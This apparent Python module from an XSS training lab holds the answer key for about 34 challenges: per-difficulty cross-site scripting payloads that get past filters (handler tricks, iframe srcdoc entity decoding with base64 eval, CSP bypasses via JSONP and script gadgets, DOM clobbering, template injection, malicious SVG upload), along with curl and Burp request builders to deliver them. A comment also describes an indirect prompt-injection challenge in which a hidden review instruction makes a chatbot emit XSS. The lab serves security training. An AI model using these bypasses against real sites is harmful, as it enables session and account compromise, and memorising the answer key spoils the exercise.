"""Per-level payloads and a "Copy as Burp / curl" request builder.

Every feature's real bypass depends on the difficulty (L2/L3 add a WAF), so the
payload shown on the page changes with the level selector.
"""
from __future__ import annotations

import shlex
from urllib.parse import quote

# Hard-level bypass. The WAF decodes URL encoding and blocks every handler and
# the words alert/confirm/prompt, but never decodes HTML entities inside an
# attribute. The browser does: srcdoc becomes a same-origin document, and
# parent.eval() runs the decoded call in the hooked top window.
_HARD_HTML = ('<iframe srcdoc="&lt;script&gt;parent.eval(atob(\'YWxlcnQoMSk=\'))'
              '&lt;/script&gt;">')

# id -> dict(kind, path, field, payloads, render)
SOLUTIONS = {
    "search": dict(kind="get", path="/search", field="q"),
    "news": dict(kind="get", path="/news", field="q"),
    "contact": dict(kind="get", path="/contact", field="msg"),
    "login": dict(kind="get", path="/login", field="user"),
    "noalert": dict(kind="get", path="/feedback", field="msg"),
    "decode": dict(kind="get", path="/coupon", field="code"),
    "cart": dict(kind="get", path="/cart", field="item"),
    "checkout": dict(kind="get", path="/checkout", field="gift"),
    "about": dict(kind="get", path="/about", field="ref"),
    "comments": dict(kind="post", path="/blog/3", field="text", render="/blog/3"),
    "reviews": dict(kind="post", path="/product/2/review", field="text",
                    render="/product/2"),
    "support": dict(kind="post", path="/support", field="text", render="/support"),
    "blind": dict(kind="post", path="/reports", field="text", render="/admin/reports"),
    "profile": dict(kind="frag", path="/account", field=""),
    "settings": dict(kind="frag", path="/settings", field=""),
    "wishlist": dict(kind="frag", path="/wishlist", field=""),
    "orderlink": dict(kind="get", path="/orders", field="ref"),
    "csp-inline": dict(kind="get", path="/csp/inline", field="q"),
    "csp-nonce": dict(kind="get", path="/csp/nonce", field="q"),
    "csp-jsonp": dict(kind="get", path="/csp/jsonp", field="q"),
    "csp-gadget": dict(kind="get", path="/csp/gadget", field="q"),
    "jquery": dict(kind="frag", path="/help", field=""),
    "postmessage": dict(kind="frag", path="/embed", field=""),
    "csti": dict(kind="get", path="/dashboard", field="q"),
    "sanitizer": dict(kind="get", path="/editor", field="html"),
    "prototype": dict(kind="get", path="/preferences", field="__proto__[extra]"),
    "chatbot": dict(kind="post", path="/assistant", field="text", render="/assistant"),
    "react": dict(kind="get", path="/react", field="msg"),
    "vue": dict(kind="get", path="/vue", field="msg"),
    "mxss": dict(kind="get", path="/mxss", field="html"),
    "clobber": dict(kind="get", path="/share", field="note"),
    "upload": dict(kind="upload", path="/avatar", field="avatar"),
    "productimg": dict(kind="get", path="/product/3", field="image_ids"),
    "nested": dict(kind="get", path="/saved", field="q"),
}


def payload_for(cid: str, level: str) -> str:
    spec = SOLUTIONS.get(cid)
    if not spec:
        return ""
    return spec["payloads"].get(level) or spec["payloads"].get("all", "")


def _enc(value: str) -> str:
    return quote(value, safe="")


def _sh(value: str) -> str:
    """Shell-quote one argument so copy/paste never breaks out of the command."""
    return shlex.quote(str(value))


def curl_command(cid: str, level: str, base: str, payload=None) -> str:
    spec = SOLUTIONS.get(cid)
    if not spec:
        return ""
    p, f = spec["path"], spec["field"]
    payload = payload if payload is not None else payload_for(cid, level)
    kind = spec["kind"]
    url = base + p
    if kind == "get":
        return "curl -sk %s" % _sh("%s?%s=%s" % (url, f, _enc(payload)))
    if kind == "path":
        return "curl -sk --path-as-is %s" % _sh(url + payload)
    if kind == "frag":
        return ("curl -sk %s\n# then open in a browser:  %s#%s"
                % (_sh(url), url, payload))
    if kind == "post":
        return ("curl -sk -X POST %s --data-urlencode %s\n"
                "# then open the render page: %s%s"
                % (_sh(url), _sh("%s=%s" % (f, payload)), base, spec["render"]))
    if kind == "header":
        return ("curl -sk -A %s -X POST %s\n"
                "# then open the staff console: %s%s"
                % (_sh(payload), _sh(url), base, spec["render"]))
    if kind == "upload":
        return ("printf '%%s' %s > evil.svg && \\\n"
                "curl -sk -F 'avatar=@evil.svg;type=image/svg+xml' %s"
                % (_sh(payload), _sh(url)))
    return ""


def burp_request(cid: str, level: str, host: str, payload=None) -> str:
    spec = SOLUTIONS.get(cid)
    if not spec:
        return ""
    p, f = spec["path"], spec["field"]
    payload = payload if payload is not None else payload_for(cid, level)
    kind = spec["kind"]
    if kind == "get":
        return ("GET %s?%s=%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Burp\r\n"
                "Connection: close\r\n\r\n" % (p, f, _enc(payload), host))
    if kind == "path":
        return ("GET %s%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Burp\r\n"
                "Connection: close\r\n\r\n# send the payload as part of the "
                "request path" % (p, payload, host))
    if kind == "frag":
        return ("# Fragment is client-side (not sent to the server).\n"
                "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Burp\r\n"
                "Connection: close\r\n\r\n# then open: http://%s%s#%s"
                % (p, host, host, p, payload))
    if kind == "post":
        body = "%s=%s" % (f, _enc(payload))
        return ("POST %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Burp\r\n"
                "Content-Type: application/x-www-form-urlencoded\r\n"
                "Content-Length: %d\r\nConnection: close\r\n\r\n%s\r\n"
                "# then GET %s to trigger it"
                % (p, host, len(body.encode()), body, spec["render"]))
    if kind == "header":
        return ("POST %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
                "Content-Length: 0\r\nConnection: close\r\n\r\n"
                "# then GET %s to trigger it" % (p, host, payload, spec["render"]))
    if kind == "upload":
        return ("# Use curl for the multipart upload:\n"
                "printf '%%s' %s > evil.svg && curl -sk -F "
                "'avatar=@evil.svg;type=image/svg+xml' %s"
                % (_sh(payload), _sh("http://%s%s" % (host, p))))
    return ""


def build(cid: str, level: str, base: str, host: str, redact: bool = False) -> dict | None:
    spec = SOLUTIONS.get(cid)
    if not spec:
        return None
    real = payload_for(cid, level)
    payload = "PAYLOAD" if redact else real
    return {
        "payload": payload,
        "answer": real,
        "curl": curl_command(cid, level, base, payload),
        "burp": burp_request(cid, level, host, payload),
        "kind": spec["kind"],
        "note": ("Fragments are client-side — open the URL in your browser."
                 if spec["kind"] == "frag" else ""),
    }


# ---------------------------------------------------------------------------
# Distinct vector per scenario per level (15 auto-firing vectors, rotated).
# ---------------------------------------------------------------------------
from urllib.parse import quote as _q

_FUNC = {"easy": "alert(1)", "medium": "confirm(1)",
         "hard": "eval(atob('YWxlcnQoMSk='))"}
_EASY_VEC = [
    "<img src=x onerror={f}>",
    "<svg onload={f}>",
    "<details open ontoggle={f}>",
    "<input autofocus onfocus={f}>",
    "<textarea autofocus onfocus={f}></textarea>",
    "<select autofocus onfocus={f}><option>x</option></select>",
    "<video src=x onerror={f}></video>",
    "<audio src=x onerror={f}></audio>",
    "<svg><animate onbegin={f} attributeName=x dur=2s></svg>",
    "<input type=image src=x onerror={f}>",
    "<button autofocus onfocus={f}>x</button>",
    "<video><source src=x onerror={f}></video>",
]
# Level 2 blacklists handlers only when they follow whitespace or a quote.
# Every vector below separates the tag from the handler with "/" instead.
_MED_VEC = [
    "<svg/onload={f}>",
    "<svg><animate/onbegin={f} attributeName=x dur=2s></svg>",
    "<svg><animateTransform/onbegin={f} attributeName=x dur=1s></svg>",
    "<svg/onload={f} data-x=1>",
    "<input/autofocus/onfocus={f} value=x>",
    "<textarea/autofocus/onfocus={f} rows=2></textarea>",
    "<select/autofocus/onfocus={f}><option>x</option><option>y</option></select>",
    "<button/autofocus/onfocus={f} class=x>y</button>",
    "<details/open/ontoggle={f}>x</details>",
    "<svg><animate/onbegin={f} attributeName=y dur=1s></svg>",
    "<input/autofocus/onfocus={f} type=text>",
    "<button/autofocus/onfocus={f} id=b>z</button>",
]
# Level 3 blocks every handler and the words alert/confirm/prompt, so the
# payload switches category: a parser differential inside an attribute. The
# WAF sees entities; the browser decodes srcdoc and runs the call in the parent
# (hooked) window.
_HARD_VEC = [
    _HARD_HTML,
    '<iframe/srcdoc="&lt;script&gt;parent.eval(atob(\'YWxlcnQoMSk=\'))&lt;/script&gt;">',
    '<iframe srcdoc="&lt;script&gt;parent[\'eval\'](atob(\'YWxlcnQoMSk=\'))&lt;/script&gt;">',
    '<iframe srcdoc="&lt;script&gt;parent.eval(atob(\'YWxlcnQoMSk=\'))&lt;/script&gt;" title=x>',
]


def _ladder(base, prefix=""):
    """Three genuinely different categories per stage: tag signature, slash-glued
    handler, parser-differential srcdoc."""
    return {
        "easy": prefix + _EASY_VEC[base % len(_EASY_VEC)].format(f=_FUNC["easy"]),
        "medium": prefix + _MED_VEC[base % len(_MED_VEC)].format(f=_FUNC["medium"]),
        "hard": prefix + _HARD_VEC[base % len(_HARD_VEC)],
    }


def _dom_ladder(base, prefix=""):
    """DOM sinks keep the original handler ladder: their client-side filters
    never block on* handlers, only script/js:/function names.

    Hard uses an image error handler rather than ``<svg onload>``: sinks that
    insert markup *after* the document load (postMessage, chat) cannot rely on
    an SVG load event firing in every Chromium version.
    """
    return {
        "easy": prefix + _EASY_VEC[base % len(_EASY_VEC)].format(f=_FUNC["easy"]),
        "medium": prefix + _MED_VEC[base % len(_MED_VEC)].format(f=_FUNC["medium"]),
        "hard": prefix + ('<img src=x onerror=%s>' % _FUNC["hard"]),
    }


_WAF_GENERIC = {"search": 0, "news": 1, "contact": 2, "comments": 3,
                "reviews": 4, "blind": 5}
for _cid, _b in _WAF_GENERIC.items():
    SOLUTIONS[_cid]["payloads"] = _ladder(_b)
SOLUTIONS["login"]["payloads"] = _ladder(6, '">')
SOLUTIONS["about"]["payloads"] = _ladder(7, "x>")
SOLUTIONS["support"]["payloads"] = _ladder(8, "x>")

_DOM_GENERIC = {"profile": 6, "jquery": 7, "postmessage": 8,
                "prototype": 9, "react": 10, "vue": 11}
for _cid, _b in _DOM_GENERIC.items():
    SOLUTIONS[_cid]["payloads"] = _dom_ladder(_b)

SOLUTIONS["cart"]["payloads"] = {
    # Parser gaps in the script element's end tag, not quote tricks.
    "easy": "</script><img src=x onerror=confirm(1)>",
    "medium": "</script ><img src=x onerror=prompt(1)>",
    "hard": "</script x><img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
}
SOLUTIONS["checkout"]["payloads"] = {
    # Quote breakout + a call the keyword list does not name.
    "easy": "';confirm(1);//",
    "medium": "';prompt(1);//",
    "hard": "';window[\"ale\"+\"rt\"](1)//",
}
SOLUTIONS["orderlink"]["payloads"] = {"easy": "alert(document.domain)",
                                      "medium": "confirm(document.domain)",
                                      "hard": "window['ale'+'rt'](document.domain)"}
SOLUTIONS["noalert"]["payloads"] = {
    "easy": "<input type=image src=1 onerror=confirm(1)>",
    "medium": "<input type=image src=2 onerror=prompt(1)>",
    "hard": "<object data=1 onerror=window['ale'+'rt'](1)>"}
SOLUTIONS["decode"]["payloads"] = {
    "easy": _q(_q(_EASY_VEC[2].format(f=_FUNC["easy"]), safe=""), safe=""),
    "medium": _q(_q(_MED_VEC[0].format(f=_FUNC["medium"]), safe=""), safe=""),
    "hard": _q(_q(_HARD_HTML, safe=""), safe=""),
}
SOLUTIONS["productimg"]["payloads"] = {
    "easy": 'x" onload="alert(1)" x="',
    "medium": 'x"/><svg/onload=confirm(1)>',
    "hard": 'x"/>' + _HARD_HTML,
}

SOLUTIONS["settings"]["payloads"] = {
    "easy": "<input/onfocus=alert(1) autofocus>",
    "medium": "<input/onfocus=confirm(1) autofocus>",
    "hard": "<svg/onload=eval(atob('YWxlcnQoMSk='))>"}
SOLUTIONS["wishlist"]["payloads"] = {
    "easy": _q(_q("<img src=x onerror=alert(1)>", safe=""), safe=""),
    "medium": _q(_q("<svg onload=confirm(1)>", safe=""), safe=""),
    "hard": _q(_q("<details open ontoggle=eval(atob('YWxlcnQoMSk='))>", safe=""), safe="")}
SOLUTIONS["csti"]["payloads"] = {
    "easy": "constructor.constructor('confirm(1)')()",
    "medium": "constructor.constructor(\"self['alert'](1)\")()",
    "hard": "constructor.constructor(\"window['alert'](1)\")()"}
SOLUTIONS["sanitizer"]["payloads"] = {
    "easy": "<img src=x onerror =alert(1)>", "medium": "<video src=x onerror =confirm(1)>",
    "hard": "<object data=x onerror =eval(atob('YWxlcnQoMSk='))>"}
SOLUTIONS["csp-inline"]["payloads"] = {
    "easy": "<script>confirm(1)</script>",
    "medium": "<script>self['alert'](1)</script>",
    "hard": "<script>window['alert'](1)</script>"}
SOLUTIONS["csp-nonce"]["payloads"] = {
    "easy": "<script nonce=n0nce-demo>confirm(1)</script>",
    "medium": "<script nonce=n0nce-demo>self['alert'](1)</script>",
    "hard": "<script nonce=n0nce-demo>window['alert'](1)</script>"}
SOLUTIONS["csp-jsonp"]["payloads"] = {
    "easy": "<script src=/api/jsonp?cb=confirm(1)></script>",
    "medium": "<script src=/api/jsonp?cb=self['alert']></script>",
    "hard": "<script src=/api/jsonp?cb=window['alert']></script>"}
SOLUTIONS["csp-gadget"]["payloads"] = {
    "easy": "<script src=/static/analytics.js?cb=confirm(1)></script>",
    "medium": "<script src=/static/analytics.js?cb=self['alert'](1)></script>",
    "hard": "<script src=/static/analytics.js?cb=window['alert'](1)></script>"}
SOLUTIONS["clobber"]["payloads"] = {
    "easy": "<a id=SHARE><a id=SHARE name=url href=javascript:confirm(1)>",
    "medium": "<a id=SHARE><a id=SHARE name=url href=javascript:self['alert'](1)>",
    "hard": "<a id=SHARE><a id=SHARE name=url href=javascript:window['alert'](1)>"}
SOLUTIONS["nested"]["payloads"] = {
    "easy": "<scr<script>ipt>alert(1)</script>",
    "medium": "<SCRIPT>alert('xss')</scri</Script>pt>",
    "hard": "<scr<script>ipt>window['ale'+'rt']('xss')</scr</script>ipt>"}
SOLUTIONS["upload"]["payloads"] = {
    "easy": "<svg onload=alert(1)></svg>", "medium": "<svg onload=confirm(1)></svg>",
    "hard": "<svg onload=eval(atob('YWxlcnQoMSk='))></svg>"}
SOLUTIONS["mxss"]["payloads"] = {
    "easy": "<input type=image src=1 onerror=alert(1)>",
    "medium": "<video src=1 onerror=confirm(1)></video>",
    "hard": "<audio src=x onerror=eval(atob('YWxlcnQoMSk='))>"}
SOLUTIONS["chatbot"]["payloads"] = {
    # Indirect prompt injection: the review hides an instruction, the model
    # emits the XSS. The bot picks a payload that survives the current filter.
    "easy": "summarize the latest review",
    "medium": "summarize the latest review",
    "hard": "summarize the latest review"}
